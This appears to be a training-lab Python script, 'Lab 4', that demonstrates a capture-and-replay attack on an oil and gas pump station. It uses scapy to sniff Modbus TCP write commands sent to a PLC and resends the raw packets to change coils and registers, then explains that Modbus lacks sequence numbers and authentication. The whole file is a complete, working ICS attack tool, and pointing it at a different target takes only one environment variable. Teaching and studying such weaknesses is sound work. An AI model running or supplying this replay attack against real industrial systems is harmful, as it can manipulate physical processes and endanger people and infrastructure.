#!/usr/bin/env python3
"""
Lab 4 — Capture & Replay Attack: Oil & Gas Pump Station
Sniffs Modbus TCP write commands and replays them later.
Demonstrates that Modbus has no sequence numbers or message authentication.

Run (as root): python3 scripts/04_replay.py --count 5
               python3 scripts/04_replay.py --count 5 --replay --delay 2
"""
import os, sys, time, argparse, struct
from colorama import Fore, Style, init
init(autoreset=True)

PLC_IP   = os.getenv("PLC_IP",   "10.10.1.10")
PLC_PORT = int(os.getenv("PLC_PORT", "502"))

try:
    from scapy.all import sniff, IP, TCP, Raw, send, sendp, Ether
except ImportError:
    print("scapy required: pip install scapy")
    sys.exit(1)

captured = []


def decode_modbus(payload: bytes):
    """Decode a Modbus TCP ADU. Returns dict or None."""
    if len(payload) < 8:
        return None
    tid, proto, length, uid, fc = struct.unpack(">HHHBB", payload[:8])
    if proto != 0:
        return None
    data = {"tid": tid, "unit": uid, "fc": fc, "raw": payload}
    if fc == 0x10 and len(payload) >= 13:  # Write Multiple Registers
        start, count = struct.unpack(">HH", payload[8:12])
        byte_count = payload[12]
        values = list(struct.unpack(f">{count}H", payload[13:13+byte_count]))
        data.update({"type": "FC16 Write Registers", "start": start, "count": count, "values": values})
    elif fc == 0x05:  # Write Single Coil
        addr, value = struct.unpack(">HH", payload[8:12])
        data.update({"type": "FC05 Write Coil", "addr": addr, "value": value})
    elif fc == 0x06:  # Write Single Register
        addr, value = struct.unpack(">HH", payload[8:12])
        data.update({"type": "FC06 Write Register", "addr": addr, "value": value})
    else:
        data["type"] = f"FC{fc:02X} ({fc})"
    return data


def packet_handler(pkt):
    if pkt.haslayer(TCP) and pkt.haslayer(Raw):
        if pkt[TCP].dport == PLC_PORT:
            decoded = decode_modbus(bytes(pkt[Raw]))
            if decoded and "Write" in decoded.get("type", ""):
                captured.append(decoded)
                print(f"  {Fore.GREEN}[+] Captured #{len(captured)}{Style.RESET_ALL} "
                      f"{decoded['type']}", end="")
                if "start" in decoded:
                    print(f"  addr={decoded['start']}  values={decoded['values']}")
                elif "addr" in decoded:
                    print(f"  addr={decoded['addr']}  value={decoded['value']}")
                else:
                    print()


def replay_packet(decoded, delay):
    """Replay a captured Modbus packet via raw TCP."""
    import socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        s.connect((PLC_IP, PLC_PORT))
        s.sendall(decoded["raw"])
        resp = s.recv(256)
        s.close()
        return True
    except Exception as e:
        return False



def _field_iface(default="eth1"):
    """The attacker's NIC on the field network (10.10.1.0/24). Interface names
    depend on Docker's attach order (eth0 = IT, eth1 = field in ot3-insider),
    so detect by address instead of trusting a fixed name."""
    try:
        import subprocess
        out = subprocess.run(["ip", "-o", "-4", "addr", "show"],
                             capture_output=True, text=True, timeout=3).stdout
        for line in out.splitlines():
            if "10.10.1." in line:
                return line.split()[1]
    except Exception:
        pass
    return default


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--count",  type=int, default=5, help="Packets to capture")
    parser.add_argument("--replay", action="store_true", help="Replay after capture")
    parser.add_argument("--delay",  type=float, default=1.0, help="Seconds between replays")
    parser.add_argument("--iface",  default=None, help="capture interface (default: auto-detect the field NIC)")
    args = parser.parse_args()
    if not args.iface:
        args.iface = _field_iface()

    print(f"\n{Fore.CYAN}{'='*62}")
    print(f"  Capture & Replay — {PLC_IP}:{PLC_PORT}")
    print(f"{'='*62}{Style.RESET_ALL}\n")

    print(f"{Fore.YELLOW}[*] Sniffing for {args.count} Modbus WRITE packets on {args.iface}...{Style.RESET_ALL}")
    print(f"  (Run an attack script in another terminal to generate traffic)\n")

    sniff(
        iface=args.iface,
        filter=f"tcp and port {PLC_PORT}",
        prn=packet_handler,
        stop_filter=lambda p: len(captured) >= args.count,
        store=False
    )

    print(f"\n{Fore.GREEN}[+] Captured {len(captured)} write commands{Style.RESET_ALL}")

    if args.replay and captured:
        print(f"\n{Fore.RED}[*] Replaying {len(captured)} packets (delay={args.delay}s)...{Style.RESET_ALL}")
        for i, pkt in enumerate(captured):
            ok = replay_packet(pkt, args.delay)
            status = f"{Fore.GREEN}OK{Style.RESET_ALL}" if ok else f"{Fore.RED}FAIL{Style.RESET_ALL}"
            print(f"  Replay #{i+1}: {pkt['type']} — {status}")
            time.sleep(args.delay)

    print(f"\n{Fore.YELLOW}  Why this works:{Style.RESET_ALL}")
    print(f"  • Modbus TCP has NO sequence numbers — replayed packets are indistinguishable")
    print(f"  • Modbus has NO message authentication — any client can send any command")
    print(f"  • An attacker who sniffs one legitimate write can replay it indefinitely\n")


if __name__ == "__main__":
    main()
